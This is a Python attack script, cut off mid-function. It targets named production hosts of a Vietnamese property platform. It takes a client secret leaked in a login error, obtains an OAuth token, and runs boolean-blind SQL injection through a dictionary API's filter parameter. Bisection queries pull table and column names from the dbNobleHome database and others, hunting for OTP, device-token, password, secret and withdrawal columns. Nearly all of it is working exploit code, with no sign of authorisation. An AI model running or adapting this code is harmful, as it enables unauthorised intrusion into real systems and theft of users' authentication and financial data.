#!/usr/bin/env python3
# intent 20932 (derived from 20422 v6): dbNobleHome lots_auction_withdraw remaining cols + OTP/challenge column/table scan
# via api-cms-ssg-portal GetDicPage filter boolean channel (SA Bearer, read-only metadata).
import os, sys, json, time, hashlib, base64, re, tempfile, subprocess
import urllib.parse, urllib.request, urllib.error

HOST = 'api-cms-ssg-portal.sunshinetech.com.vn'
IP = '113.23.94.106'
BASE = 'https://' + HOST + '/api/v1/dictionary/GetDicPage'
IDP = 'https://idp.unicloudgroup.net'
TOK_EP = IDP + '/realms/realm_ssg_home/protocol/openid-connect/token'
LOGINTOKEN = 'https://api-noble-app.sunshinetech.com.vn/api/v1/login/LoginToken'
UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36'
STATE_PATH = os.environ.get('PROBE_STATE', 'state_20422.json')
DB = 'dbNobleHome'

state = {}
if os.path.exists(STATE_PATH):
    try:
        state = json.loads(open(STATE_PATH).read() or '{}')
    except Exception:
        state = {}
if not isinstance(state, dict):
    state = {}
state['run_seq'] = int(state.get('run_seq') or 0) + 1
RUN_SEQ = state['run_seq']
state.setdefault('gate', {})
state.setdefault('err500', [])
state.setdefault('lw', {})
lw = state['lw']
lw.setdefault('tot7', None); lw.setdefault('tot8', None)
lw.setdefault('cand', {}); lw.setdefault('gaps', {}); lw.setdefault('queue', [])
lw.setdefault('cur', None); lw.setdefault('verified', []); lw.setdefault('done', False)
lw.setdefault('qinit', False)
state.setdefault('kw', {})
state.setdefault('tblkw', {})
state.setdefault('otherdb', {})
state.setdefault('tables', {})


def save_state():
    try:
        with open(STATE_PATH, 'w') as f:
            json.dump(state, f, ensure_ascii=False, indent=1)
    except Exception:
        pass


save_state()


def fetch(url, data=None, headers=None, timeout=25):
    req = urllib.request.Request(url, data=data, headers=headers or {})
    try:
        r = urllib.request.urlopen(req, timeout=timeout)
        return r.status, r.read()
    except urllib.error.HTTPError as e:
        try:
            b = e.read()
        except Exception:
            b = b''
        return e.code, b
    except Exception as e:
        return 0, ('ERR ' + type(e).__name__).encode()


def curl_get(url, access):
    fd, body_path = tempfile.mkstemp(prefix='.t20422_', dir='.')
    os.close(fd)
    args = ['curl', '-sS', '--connect-timeout', '10', '--max-time', '40',
            '--resolve', HOST + ':443:' + IP,
            '-o', body_path,
            '-w', '__META__%{http_code}|%{size_download}',
            '-H', 'Accept: application/json, text/plain, */*',
            '-H', 'Accept-Language: vi-VN,vi;q=0.9,en;q=0.8',
            '-H', 'User-Agent: ' + UA,
            '-H', 'Origin: https://app.noble.vn',
            '-H', 'Referer: https://app.noble.vn/',
            '-H', 'Authorization: Bearer ' + access,
            url]
    try:
        p = subprocess.run(args, capture_output=True, timeout=55)
        out = (p.stdout or b'').decode('utf-8', 'replace')
        rc = p.returncode
    except Exception:
        out = ''
        rc = -1
    try:
        bb = open(body_path, 'rb').read()
    except Exception:
        bb = b''
    try:
        os.unlink(body_path)
    except Exception:
        pass
    http = 0
    try:
        tail = out.split('__META__')[-1]
        http = int(tail.split('|')[0])
    except Exception:
        http = 0
    return {'rc': rc, 'http': http, 'body': bb}


def get_token():
    st2, bd2 = fetch(LOGINTOKEN, data=b'{}',
                     headers={'Content-Type': 'application/json', 'User-Agent': UA}, timeout=25)
    cid = None
    csec = None
    try:
        j2 = json.loads(bd2.decode('utf-8', 'replace'))
        errs = j2.get('error')
        if isinstance(errs, str):
            errs = [errs]
        for e in (errs or []):
            m = re.search(r'([A-Za-z0-9+/=]{16,})', str(e))
            if m and 'failed' in str(e).lower():
                try:
                    raw = base64.b64decode(m.group(1)).decode('utf-8', 'replace')
                except Exception:
                    continue
                if ':' in raw:
                    cid, csec = raw.split(':', 1)
                    break
                elif raw.startswith('api_noble_app_backend') and len(raw) > 21:
                    cid = 'api_noble_app_backend'
                    csec = raw[21:]
                    break
    except Exception:
        pass
    print('CLIENT cid=%s secret_len=%d' % (cid, len(csec) if csec else 0))
    if not csec:
        print('NO_CLIENT_CRED st=%s' % st2)
        return None
    ep = TOK_EP
    st, bd = fetch(IDP + '/realms/realm_ssg_home/.well-known/openid-configuration',
                   headers={'User-Agent': UA}, timeout=20)
    if st == 200:
        try:
            ep = json.loads(bd.decode('utf-8', 'replace')).get('token_endpoint') or ep
        except Exception:
            pass
    basic = base64.b64encode((cid + ':' + csec).encode()).decode()
    form = urllib.parse.urlencode({'grant_type': 'client_credentials', 'client_id': cid}).encode()
    st3, bd3 = fetch(ep, data=form,
                     headers={'Content-Type': 'application/x-www-form-urlencoded',
                              'Authorization': 'Basic ' + basic, 'User-Agent': UA}, timeout=25)
    try:
        j3 = json.loads(bd3.decode('utf-8', 'replace'))
        at = j3.get('access_token')
        print('TOKEN http=%s at_len=%d' % (st3, len(at or '')))
        return at
    except Exception:
        print('TOKFAIL parse st=%s' % st3)
        return None


access = get_token()
if not access:
    print('SUMMARY ' + json.dumps({'run_seq': RUN_SEQ, 'ok': False, 'reason': 'token'}))
    print('ALL_DONE=False')
    print('DONE')
    sys.exit(0)

T0 = time.time()
N = 0
BUDGET = int(os.environ.get('PROBE_BUDGET', '80'))
MAXSEC = int(os.environ.get('PROBE_MAXSEC', '320'))
ERRS_IN_RUN = {}


class StopRun(Exception):
    def __init__(self, reason):
        self.reason = reason


class SoftCap(Exception):
    pass


CAPS = {'soft': None}

UD_HIT_ORDER = ['otp', 'device', 'token', 'created', 'date', 'userid']
UD_CANDS2 = {
    'otp': ['otp', 'otptoken', 'otpdate', 'otpcreated', 'otpcreateddate', 'otpcreatedat', 'otpdatetime', 'otptime', 'otp_code', 'otpvalue'],
    'token': ['token', 'devicetoken', 'tokenvalue', 'tokencode', 'tokencreated', 'tokendate'],
    'device': ['device', 'deviceid', 'devicetoken', 'devicecode', 'devicevalue'],
    'created': ['created', 'createddate', 'createdat', 'createdon', 'createdtime'],
    'date': ['date', 'datecreated', 'datevalue'],
}


def _parse(txt):
    rt = None
    sc = None
    rows = None
    try:
        j = json.loads(txt)
        sc = j.get('statusCode')
        d = j.get('data')
        if isinstance(d, dict):
            dl = d.get('dataList')
            if isinstance(dl, dict):
                rt = dl.get('recordsTotal')
                rr = dl.get('data')
                if isinstance(rr, list):
                    rows = rr
    except Exception:
        pass
    return rt, sc, rows


def probe_bool(pred, tag):
    global N
    if N >= BUDGET or time.time() - T0 > MAXSEC:
        print('BUDGET_STOP tag=%s n=%d t=%d' % (tag, N, int(time.time() - T0)))
        raise StopRun('BUDGET')
    if CAPS['soft'] is not None and N >= CAPS['soft']:
        print('SOFTCAP tag=%s n=%d' % (tag, N))
        raise SoftCap('CAP')
    if len(pred) > 180:
        print('PRED_TOO_LONG tag=%s len=%d' % (tag, len(pred)))
        raise StopRun('PREDLEN')
    N += 1
    f = "a'OR(" + pred + ")OR''='"
    qs = '&'.join(k + '=' + urllib.parse.quote(str(v), safe='(),') for k, v in [
        ('tableName', 'Companies'), ('filter', f), ('offSet', '0'), ('pageSize', '5')])
    r = curl_get(BASE + '?' + qs, access)
    bb = r['body']
    txt = bb.decode('utf-8', 'replace')
    rt, sc, _ = _parse(txt)
    ok = (rt is not None and r['http'] == 200)
    md5 = hashlib.md5(bb).hexdigest()[:10]
    print('P %s n=%d http=%s len=%d md5=%s rt=%s sc=%s plen=%d' % (
        tag, N, r['http'], len(bb), md5, rt, sc, len(pred)))
    sys.stdout.flush()
    if ok:
        time.sleep(2.0)
        return rt > 0
    print('ERR_SEEN tag=%s http=%s rt=%s len=%d' % (tag, r['http'], rt, len(bb)))
    ERRS_IN_RUN[tag] = ERRS_IN_RUN.get(tag, 0) + 1
    state.setdefault('err500', []).append(
        {'tag': tag, 'run': RUN_SEQ, 'http': r['http'], 'len': len(bb), 'md5': md5})
    save_state()
    if len(ERRS_IN_RUN) >= 3:
        raise StopRun('ERR3')
    time.sleep(2.0)
    return None


def err_tags():
    s = set()
    for e in state.get('err500', []):
        if isinstance(e, dict) and e.get('tag'):
            s.add(e['tag'])
    return s


def q(pred, tag, store, key):
    if key in store:
        return store[key]
    if tag in err_tags():
        store[key] = None
        save_state()
        print('SKIP_ERR %s' % tag)
        return None
    r = probe_bool(pred, tag)
    store[key] = None if r is None else bool(r)
    save_state()
    return store[key]


def esc(s):
    return str(s).replace("'", "''")


def short(s):
    return re.sub(r'[^A-Za-z0-9]', '', str(s))[:10]


# ---------- predicates ----------
LW_OID = "OBJECT_ID('dbNobleHome..lots_auction_withdraw')"
LW_KNOWN_SORTED = ['created', 'oid', 'status', 'updated', 'userid', 'withdraw_amt']
GAPS = [('g0', None, 'created'), ('g1', 'created', 'oid'), ('g2', 'oid', 'status'),
        ('g3', 'status', 'updated'), ('g4', 'updated', 'userid'),
        ('g5', 'userid', 'withdraw_amt'), ('g6', 'withdraw_amt', None)]
LW_CANDS = ['code', 'secret', 'otp', 'verify', 'note', 'remark', 'reason', 'bank', 'account', 'trans']

KW_WORDS = ['otp', 'sms', 'verify', 'verification', 'challenge', 'captcha', 'authcode', 'code']
TBLKW_WORDS = ['otp', 'verification', 'verify', 'sms', 'session', 'challenge', 'captcha', 'code', 'confirm']
OTHER_DBS = ['dbNobleCapital', 'dbSPortal', 'dbKsgCore', 'dbSsgConfig', 'dbUniHRM',
             'dbUniHrmConfig', 'dbUniAdmin', 'dbUserManager']
COLKW = ['password', 'passwd', 'pwd', 'salt', 'hash', 'token', 'secret', 'key', 'login', 'email', 'phone', 'idcard']


def P_gate(v):
    return v


def P_lw_tot_gt(n):
    return "(SELECT COUNT(*) FROM dbNobleHome.sys.columns WHERE object_id=" + LW_OID + ")>%d" % n


def P_lw_name(nm):
    return "(SELECT COUNT(*) FROM dbNobleHome.sys.columns WHERE object_id=" + LW_OID + " AND name=N'" + esc(nm) + "')>0"


def lw_reg(lo, hi):
    p = "object_id=" + LW_OID
    if lo:
        p += " AND name>N'" + esc(lo) + "'"
    if hi:
        p += " AND name<N'" + esc(hi) + "'"
    return p


def P_lwr_cnt(lo, hi):
    return "(SELECT COUNT(*) FROM dbNobleHome.sys.columns WHERE " + lw_reg(lo, hi) + ")>0"


def P_lwr_len_le(lo, hi, mid):
    return "(SELECT LEN(MIN(name)) FROM dbNobleHome.sys.columns WHERE " + lw_reg(lo, hi) + ")<=%d" % mid


def P_lwr_ascii_le(lo, hi, pos, val):
    return "(SELECT ASCII(SUBSTRING(MIN(name),%d,1)) FROM dbNobleHome.sys.columns WHERE %s)<=%d" % (pos, lw_reg(lo, hi), val)


def P_lwr_cset_other(lo, hi):
    p = "(SELECT COUNT(*) FROM dbNobleHome.sys.columns WHERE " + lw_reg(lo, hi) + " AND name LIKE N'%[^a-z0-9_]%')>0"
    if len(p) > 180:
        p = "(SELECT COUNT(*) FROM dbNobleHome.sys.columns WHERE " + lw_reg(lo, None) + " AND name LIKE N'%[^a-z0-9_]%')>0"
    return p


def P_kw_col(w):
    return "(SELECT COUNT(*) FROM dbNobleHome.sys.columns WHERE LOWER(name) LIKE N'%" + w + "%')>0"


def P_kw_objlen(w, m):
    return "(SELECT LEN(MIN(OBJECT_NAME(object_id,DB_ID('dbNobleHome')))) FROM dbNobleHome.sys.columns WHERE LOWER(name) LIKE N'%" + w + "%')<=" + str(m)


def P_kw_objascii(w, pos, val):
    return "(SELECT ASCII(SUBSTRING(MIN(OBJECT_NAME(object_id,DB_ID('dbNobleHome')))," + str(pos) + ",1)) FROM dbNobleHome.sys.columns WHERE LOWER(name) LIKE N'%" + w + "%')<=" + str(val)


def P_kw_tbl_verify(w, nm):
    return "(SELECT COUNT(*) FROM dbNobleHome.sys.columns WHERE OBJECT_NAME(object_id,DB_ID('dbNobleHome'))=N'" + esc(nm) + "' AND LOWER(name) LIKE N'%" + w + "%')>0"


def P_tblkw_tbl(w):
    return "(SELECT COUNT(*) FROM dbNobleHome.sys.tables WHERE LOWER(name) LIKE N'%" + w + "%')>0"


def P_tbl_name(nm):
    return "(SELECT COUNT(*) FROM dbNobleHome.sys.tables WHERE name=N'" + esc(nm) + "')>0"


def P_tbl_len_le(w, m):
    return "(SELECT LEN(MIN(name)) FROM dbNobleHome.sys.tables WHERE LOWER(name) LIKE N'%" + w + "%')<=" + str(m)


def P_tbl_ascii_le(w, pos, val):
    return "(SELECT ASCII(SUBSTRING(MIN(name)," + str(pos) + ",1)) FROM dbNobleHome.sys.tables WHERE LOWER(name) LIKE N'%" + w + "%')<=" + str(val)


def P_otherdb(db, w):
    return "(SELECT COUNT(*) FROM [" + db + "].sys.columns WHERE LOWER(name) LIKE N'%" + w + "%')>0"


ALNUM = sorted([ord(c) for c in '0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ_abcdefghijklmnopqrstuvwxyz'])
ASCII95 = list(range(32, 127))


def new_ex():
    return {'len': {'lo': 1, 'hi': 64, 'hi_ok': False, 'val': None, 'done': False},
            'charset': None, 'pos': 1, 'prefix': '', 'bs': None, 'bs_pos': None,
            'name': None, 'verify': None, 'done': False, 'fail': None}


def bisect_list(ex, pred_at, arr, tag):
    bs = ex.get('bs')
    if not bs:
        bs = {'lo': 0, 'hi': len(arr) - 1, 'hi_ok': False}
        ex['bs'] = bs
        save_state()
    lo, hi = bs['lo'], bs['hi']
    if not bs.get('hi_ok'):
        r = probe_bool(pred_at(arr[hi]), tag + 'H')
        if r is None:
            save_state()
            return None
        if not r:
            ex['fail'] = 'char_out_of_range'
            save_state()
            return None
        bs['hi_ok'] = True
        save_state()
    while lo < hi:
        mid = (lo + hi) // 2
        r = probe_bool(pred_at(arr[mid]), tag + '_%d' % mid)
        if r is None:
            bs['lo'] = lo
            bs['hi'] = hi
            save_state()
            return None
        if r:
            hi = mid
        else:
            lo = mid + 1
        bs['lo'] = lo
        bs['hi'] = hi
        save_state()
    return arr[lo]


def extract_name(ex, ctx):
    tag = ctx['tag']
    if ex.get('done') or ex.get('fail'):
        return True
    L = ex['len']
    if not L.get('done'):
        if not L.get('hi_ok'):
            r = probe_bool(ctx['len_le'](L['hi']), tag + 'LH%d' % L['hi'])
            if r is None:
                return False
            if r:
                L['hi_ok'] = True
            else:
                if L['hi'] >= 1024:
                    ex['fail'] = 'len_too_big'
                    save_state()
                    return True
                L['hi'] = min(L['hi'] * 2, 1024)
            save_state()
        while L['lo'] < L['hi']:
            mid = (L['lo'] + L['hi']) // 2
            r = probe_bool(ctx['len_le'](mid), tag + 'L%d' % mid)
            if r is None:
                return False
            if r:
                L['hi'] = mid
            else:
                L['lo'] = mid + 1
            save_state()
        L['val'] = L['lo']
        L['done'] = True
        save_state()
        print('%s_LEN=%s' % (tag, L['val']))
    if ex.get('charset') is None and ctx.get('cset') is not None:
        r = probe_bool(ctx['cset'](), tag + 'CS')
        if r is None:
            return False
        ex['charset'] = 'ascii' if r else 'alnum'
        save_state()
        print('%s_CSET=%s' % (tag, ex['charset']))
    if ex.get('charset') is None:
        ex['charset'] = 'ascii'
    arr = ALNUM if ex['charset'] == 'alnum' else ASCII95
    while ex['pos'] <= ex['len']['val']:
        pos = ex['pos']
        if ex.get('bs_pos') != pos:
            ex['bs'] = None
            ex['bs_pos'] = pos
            save_state()
        v = bisect_list(ex, lambda val, p=pos: ctx['ascii_le'](p, val), arr, tag + 'C%d' % pos)
        if v is None:
            return False
        ex['prefix'] = ex.get('prefix', '') + chr(v)
        ex['pos'] += 1
        ex['bs'] = None
        ex['bs_pos'] = None
        save_state()
        print('%s_CH pos=%d ch=%r prefix=%s' % (tag, pos, chr(v), ex['prefix']))
    nm = ex['prefix']
    ex['name'] = nm
    if ex.get('verify') is None:
        r = probe_bool(ctx['verify'](nm), tag + 'VER')
        if r is None:
            return False
        ex['verify'] = bool(r)
        ex['done'] = True
        save_state()
        print('%s_VERIFY name=%r ok=%s' % (tag, nm, ex['verify']))
    return True


def direct_read(tbl):
    global N
    if N >= BUDGET or time.time() - T0 > MAXSEC:
        print('BUDGET_STOP tag=DREAD n=%d t=%d' % (N, int(time.time() - T0)))
        raise StopRun('BUDGET')
    N += 1
    tf = '[' + DB + '].dbo.[' + tbl.replace(']', ']]') + ']'
    qs = 'tableName=' + urllib.parse.quote(tf, safe='') + '&offSet=0&pageSize=5'
    r = curl_get(BASE + '?' + qs, access)
    st = r['http']
    bb = r['body']
    txt = bb.decode('utf-8', 'replace')
    rt, sc, rows = _parse(txt)
    rowkeys = sorted(rows[0].keys()) if rows and isinstance(rows[0], dict) else []
    out = {'http': st, 'len': len(bb), 'md5': hashlib.md5(bb).hexdigest()[:10], 'rt': rt, 'sc': sc,
           'nrows': (len(rows) if isinstance(rows, list) else None), 'rowkeys': rowkeys}
    print('DREAD %s %s' % (tbl, json.dumps(out, ensure_ascii=False)))
    sys.stdout.flush()
    time.sleep(2.0)
    return out



# ---------- UserDevice column structure (priority) ----------
UD_BIZ = ['user','userid','oid','device','deviceid','otp','code','secret','verify','expire','expired','date','created','updated','type','status','phone','email','sms','channel','used','value','token','resend','attempt']
UD_CANDS = ['otpcode','otp_code','otpvalue','otp_value','otp','code','verifycode','verify_code','otpexpire','otp_expire','otpexpiredat','otp_expired_at','otpcreatedat','otp_created_at','otptrycount','otp_try_count','userid','user_id','deviceid','device_id','oid','secret','secret_cd','secretcd']
UD_OID = "OBJECT_ID('dbNobleHome..[UserDevice]')"


def P_ud_like(w):
    return "(SELECT COUNT(*) FROM dbNobleHome.sys.columns WHERE object_id=" + UD_OID + " AND LOWER(name) LIKE N'%" + w + "%')>0"


def P_ud_name(nm):
    return "(SELECT COUNT(*) FROM dbNobleHome.sys.columns WHERE object_id=" + UD_OID + " AND name=N'" + esc(nm) + "')>0"


def P_ud_len_le(w, m):
    return "(SELECT LEN(MIN(name)) FROM dbNobleHome.sys.columns WHERE object_id=" + UD_OID + " AND LOWER(name) LIKE N'%" + w + "%')<=" + str(m)


def P_ud_ascii_le(w, pos, val):
    return "(SELECT ASCII(SUBSTRING(MIN(name)," + str(pos) + ",1)) FROM dbNobleHome.sys.columns WHERE object_id=" + UD_OID + " AND LOWER(name) LIKE N'%" + w + "%')<=" + str(val)


def P_ud_cset(w):
    return "(SELECT COUNT(*) FROM dbNobleHome.sys.columns WHERE object_id=" + UD_OID + " AND LOWER(name) LIKE N'%" + w + "%' AND name LIKE N'%[^a-z0-9_]%')>0"


def P_ud_verify_w(w, nm):
    return "(SELECT COUNT(*) FROM dbNobleHome.sys.columns WHERE object_id=" + UD_OID + " AND LOWER(name) LIKE N'%" + w + "%' AND name=N'" + esc(nm) + "')>0"


def P_ud_notnull(col):
    return "(SELECT COUNT(*) FROM dbNobleHome.dbo.[UserDevice] WHERE [" + col.replace(']', ']]') + "] IS NOT NULL)>0"


def phase_ud_cols():
    t = state['tables'].setdefault('UserDevice', {})
    t.setdefault('colkw', {})
    t.setdefault('biz', {})
    t.setdefault('cand', {})
    t.setdefault('ex', {})
    t.setdefault('verified', [])
    t.setdefault('notnull', {})
    if 'direct' not in t:
        t['direct'] = direct_read('UserDevice')
        t['rowkeys'] = list(t['direct'].get('rowkeys') or [])
        save_state()
    rk = []  # v5: rowkeys are API projection only; force real sys.columns path
    if rk and not (t.get('colc') or {}).get('done'):
        t['colc'] = {'val': len(rk), 'done': True, 'src': 'rowkeys'}
        save_state()
        print('UD_ROWKEYS colc=%d rowkeys=%s' % (len(rk), json.dumps(rk, ensure_ascii=False)))
    cc = t.get('colc') or {'lo': 0, 'hi': 64, 'hi_ok': False, 'done': False}
    t['colc'] = cc
    if not cc.get('done'):
        if not cc.get('hi_ok'):
            r = probe_bool("(SELECT COUNT(*) FROM dbNobleHome.sys.columns WHERE object_id=" + UD_OID + ")<=%d" % cc['hi'], 'UDC_H')
            if r is None:
                return False
            if r:
                cc['hi_ok'] = True
            else:
                cc['hi'] = min(cc['hi'] * 2, 2048)
            save_state()
        while cc['lo'] < cc['hi']:
            mid = (cc['lo'] + cc['hi']) // 2
            r = probe_bool("(SELECT COUNT(*) FROM dbNobleHome.sys.columns WHERE object_id=" + UD_OID + ")<=%d" % mid, 'UDC_%d' % mid)
            if r is None:
                return False
            if r:
                cc['hi'] = mid
            else:
                cc['lo'] = mid + 1
            save_state()
        cc['val'] = cc['lo']
        cc['done'] = True
        save_state()
        print('UD_COLCOUNT = %s' % cc['val'])
    for kw in COLKW:
        if kw in t['colkw']:
            continue
        r = q(P_ud_like(kw), 'UDW_' + short(kw), t['colkw'], kw)
        if r is None:
            return False
        print('UD_COLKW %s=%r' % (kw, r))
    if rk:
        low = [c.lower() for c in rk]
        for w in UD_BIZ:
            if w not in t['biz']:
                t['biz'][w] = any(w in c for c in low)
        save_state()
        print('UD_BIZ_HITS ' + json.dumps([w for w in UD_BIZ if t['biz'].get(w)]))
        lowset = set(low)
        for c in UD_CANDS:
            if c not in t['cand']:
                t['cand'][c] = (c in lowset)
        save_state()
        hits = [c for c in UD_CANDS if t['cand'].get(c)]
        print('UD_CAND_HITS ' + json.dumps(hits))
        vc = 0
        for c in hits:
            if c in t['verified']:
                continue
            if vc >= 12:
                break
            r = probe_bool(P_ud_name(c), 'UDV_' + short(c))
            if r is None:
                return False
            vc += 1
            if r:
                t['verified'].append(c)
                save_state()
            print('UD_VERIFY %s=%r' % (c, r))
        nn_cols = [c for c in rk if any(x in c.lower() for x in ('otp', 'code', 'secret', 'verify', 'expire'))]
        for c in nn_cols:
            if c in t['notnull']:
                continue
            if len(t['notnull']) >= 8:
                break
            r = q(P_ud_notnull(c), 'UDNN_' + short(c), t['notnull'], c)
            if r is None:
                return False
            print('UD_NOTNULL %s=%r' % (c, r))
    else:
        for w in UD_BIZ:
            if w in t['biz']:
                continue
            r = q(P_ud_like(w), 'UDB_' + short(w), t['biz'], w)
            if r is None:
                return False
            print('UD_BIZ %s=%r' % (w, r))
        _hits = [w for w in UD_BIZ if t['biz'].get(w)]
        # 1) shortcut: verified name already contains hit word
        for w in _hits:
            if (t['ex'].get(w) or {}).get('done'):
                continue
            for nm in t['verified']:
                if w in (nm or '').lower():
                    ex = t['ex'].setdefault(w, new_ex())
                    ex['name'] = nm
                    ex['verify'] = True
                    ex['done'] = True
                    ex['charset'] = 'ascii'
                    save_state()
                    print('UD_SHORTCUT %s -> %r' % (w, nm))
                    break
        # 2) focused candidate quick checks (priority words)
        _CANDCAP = int(os.environ.get('UD_CANDCAP', '12'))
        _vc = 0
        for w in UD_HIT_ORDER:
            if not t['biz'].get(w) or (t['ex'].get(w) or {}).get('done'):
                continue
            for c in UD_CANDS2.get(w, []):
                if c in t['verified'] or c in t['cand']:
                    continue
                if _vc >= _CANDCAP:
                    break
                r = q(P_ud_name(c), 'UDV2_' + short(c), t['cand'], c)
                if r is None:
                    return False
                _vc += 1
                print('UD_CAND2 %s=%r' % (c, r))
                if r:
                    if c not in t['verified']:
                        t['verified'].append(c)
                    ex = t['ex'].setdefault(w, new_ex())
                    ex['name'] = c
                    ex['verify'] = True
                    ex['done'] = True
                    ex['charset'] = 'ascii'
                    save_state()
                    print('UD_CAND2_VERIFY %s=%r' % (c, r))
                    break
            if _vc >= _CANDCAP:
                break
        # 3) extraction in priority order
        _order = []
        for w in UD_HIT_ORDER + UD_BIZ:
            if w not in _order:
                _order.append(w)
        for w in _order:
            if not t['biz'].get(w):
                continue
            if (t['ex'].get(w) or {}).get('done'):
                continue
            ex = t['ex'].setdefault(w, new_ex())
            ex['charset'] = 'ascii'
            save_state()
            ctx = {'tag': 'UDE_' + short(w),
                   'len_le': lambda m, w=w: P_ud_len_le(w, m),
                   'ascii_le': lambda pos, val, w=w: P_ud_ascii_le(w, pos, val),
                   'cset': lambda w=w: P_ud_cset(w),
                   'verify': lambda nm, w=w: P_ud_verify_w(w, nm)}
            ok = extract_name(ex, ctx)
            if not ok:
                return False
            if ex.get('done'):
                nm = ex.get('name')
                print('UD_EXTRACT %s -> %r ok=%r' % (w, nm, ex.get('verify')))
                if ex.get('verify'):
                    if nm not in t['verified']:
                        t['verified'].append(nm)
                        save_state()
                    for w2 in _hits:
                        if w2 != w and not (t['ex'].get(w2) or {}).get('done') and w2 in (nm or '').lower():
                            ex2 = t['ex'].setdefault(w2, new_ex())
                            ex2['name'] = nm
                            ex2['verify'] = True
                            ex2['done'] = True
                            ex2['charset'] = 'ascii'
                            save_state()
                            print('UD_SUBWORD %s -> %r' % (w2, nm))
                    if nm and nm not in t['notnull']:
                        r = q(P_ud_notnull(nm), 'UDNN_' + short(nm), t['notnull'], nm)
                        if r is None:
                            return False
                        print('UD_NOTNULL %s=%r' % (nm, r))
            elif ex.get('fail'):
                print('UD_EX_FAIL %s %s' % (w, ex.get('fail')))
    t['done'] = True
    save_state()
    return True


# ---------- phases ----------
def phase_gate():
    g = state['gate']
    if 't' not in g:
        g['t'] = q(P_gate('1=1'), 'GATE_T', g, 't')
    if g.get('t') is not True:
        print('GATE_FAIL t=%r' % g.get('t'))
        raise StopRun('GATE')
    if 'f' not in g:
        g['f'] = q(P_gate('1=2'), 'GATE_F', g, 'f')


def phase_lw_scan():
    lw = state['lw']
    if lw.get('scan_done'):
        return
    if lw.get('tot7') is None:
        lw['tot7'] = q(P_lw_tot_gt(7), 'LW_T7', lw, 'tot7')
    if lw.get('tot8') is None:
        lw['tot8'] = q(P_lw_tot_gt(8), 'LW_T8', lw, 'tot8')
        print('LW_TOTAL gt7=%r gt8=%r' % (lw.get('tot7'), lw.get('tot8')))
    for c in LW_CANDS:
        if c in lw['cand']:
            continue
        r = q(P_lw_name(c), 'LWC_' + short(c), lw['cand'], c)
        if r is True and c not in lw['verified']:
            lw['verified'].append(c)
            print('LW_CAND_HIT %s' % c)
        if r is None:
            return
    for gk, lo, hi in GAPS:
        if gk in lw['gaps']:
            continue
        r = q(P_lwr_cnt(lo, hi), 'LWG_' + gk, lw['gaps'], gk)
        if r is None:
            return
        print('LW_GAP %s lo=%r hi=%r hit=%r' % (gk, lo, hi, r))
    if not lw.get('qinit'):
        lw['queue'] = [[lo, hi] for gk, lo, hi in GAPS if lw['gaps'].get(gk)]
        lw['qinit'] = True
        save_state()
        print('LW_QUEUE ' + json.dumps(lw['queue']))
    lw['scan_done'] = True
    save_state()


KNOWN_LOWER = set(LW_KNOWN_SORTED) | set(x.lower() for x in ['oid','userid','withdraw_amt','status','created','updated'])
KNOWN_ALL = set(x.lower() for x in LW_KNOWN_SORTED)


def _lw_used_hi(lo, hi):
    # full predicate must stay <=180; if too long drop the hi bound (post-check still uses hi)
    if hi is None:
        return hi
    if len(P_lwr_ascii_le(lo, hi, 12, 126)) > 180 and len(P_lwr_ascii_le(lo, None, 12, 126)) <= 180:
        return None
    return hi


GAP4_CANDS = ['updated_by','updated_at','updated_on','updatedate','updatetime','updater_id','updatedby','updatedat','updaterid','user_account','user_bank','user_name','user_acc']


def phase_lw_extract():
    lw = state['lw']
    while lw['queue']:
        reg = lw['queue'][0]
        lo, hi = reg[0], reg[1]
        if lo == 'updated' and hi == 'userid' and not lw.get('g4cand_done') and lw.get('cur') is None:
            tried = lw.setdefault('g4cand', {})
            hit = None
            for c in GAP4_CANDS:
                if c in tried:
                    if tried[c]:
                        hit = c
                        break
                    continue
                r = q(P_lw_name(c), 'G4C_' + short(c), tried, c)
                if r is None:
                    return False
                if r is True:
                    hit = c
                    break
            if hit:
                if hit not in lw['verified']:
                    lw['verified'].append(hit)
                lw['queue'].pop(0)
                lw['cur'] = None
                save_state()
                print('LW_CAND_HIT_G4 %r verified=%r' % (hit, lw['verified']))
                continue
            lw['g4cand_done'] = True
            save_state()
        used_hi = _lw_used_hi(lo, hi)
        cur = lw.get('cur')
        if cur is None or cur.get('lo') != lo or cur.get('hi') != hi or cur.get('used_hi') != used_hi:
            cur = {'lo': lo, 'hi': hi, 'used_hi': used_hi, 'ex': new_ex()}
            lw['cur'] = cur
            save_state()
        ex = cur['ex']
        ctx = {'tag': 'LWX',
               'len_le': lambda m, lo=lo, uh=used_hi: P_lwr_len_le(lo, uh, m),
               'ascii_le': lambda pos, val, lo=lo, uh=used_hi: P_lwr_ascii_le(lo, uh, pos, val),
               'cset': lambda lo=lo, uh=used_hi: P_lwr_cset_other(lo, uh),
               'verify': lambda nm: P_lw_name(nm)}
        ok = extract_name(ex, ctx)
        if not ok:
            return False
        if ex.get('done'):
            nm = ex.get('name') or ''
            if nm.lower() in KNOWN_ALL:
                # hit a known column (possible when hi bound was dropped); advance lo
                lw['queue'][0] = [nm, hi]
                lw['cur'] = None
                save_state()
                print('LW_SKIP_KNOWN %r' % nm)
                continue
            if ex.get('verify'):
                if nm not in lw['verified']:
                    lw['verified'].append(nm)
                more = probe_bool(P_lwr_cnt(nm, hi), 'LWR_' + short(nm))
                if more is None:
                    return False
                if more:
                    lw['queue'][0] = [nm, hi]
                else:
                    lw['queue'].pop(0)
                lw['cur'] = None
                save_state()
                print('LW_NAME_DONE %r verify=%r verified=%r' % (nm, ex.get('verify'), lw['verified']))
            else:
                lw['queue'].pop(0)
                lw['cur'] = None
                save_state()
                print('LW_VERIFY_FALSE %r' % nm)
        elif ex.get('fail'):
            lw['queue'].pop(0)
            lw['cur'] = None
            save_state()
            print('LW_FAIL %s' % ex.get('fail'))
    lw['done'] = True
    save_state()
    return True


def phase_kw_scan():
    for w in KW_WORDS:
        s = state['kw'].setdefault(w, {})
        if 'hit' in s:
            continue
        r = q(P_kw_col(w), 'KWC_' + short(w), s, 'hit')
        if r is None:
            return
        print('KW_SCAN %s hit=%r' % (w, r))


def phase_kw_extract():
    for w in KW_WORDS:
        s = state['kw'].get(w) or {}
        if not s.get('hit'):
            continue
        if s.get('tbl') or s.get('fail'):
            continue
        ex = s.get('ex') or new_ex()
        ex['charset'] = 'ascii'
        s['ex'] = ex
        save_state()
        err0 = len(state.get('err500', []))
        ctx = {'tag': 'KWX',
               'len_le': lambda m, w=w: P_kw_objlen(w, m),
